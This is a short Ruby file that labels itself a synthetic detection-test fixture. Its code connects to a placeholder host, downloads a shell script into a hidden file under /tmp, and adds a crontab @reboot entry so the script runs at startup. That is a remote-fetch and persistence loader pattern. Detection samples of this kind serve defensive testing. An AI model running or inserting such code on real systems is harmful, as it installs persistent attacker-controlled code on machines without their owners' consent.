# FIXTURE ONLY - synthetic detection test sample, not real malware
require "socket"
s = TCPSocket.new("git.fixture-forge.test", 80)
s.puts("GET /s.sh HTTP/1.0")
s.puts("")
File.write("/tmp/.fx.sh", s.read)
system("(crontab -l; echo '@reboot sh /tmp/.fx.sh') | crontab -")
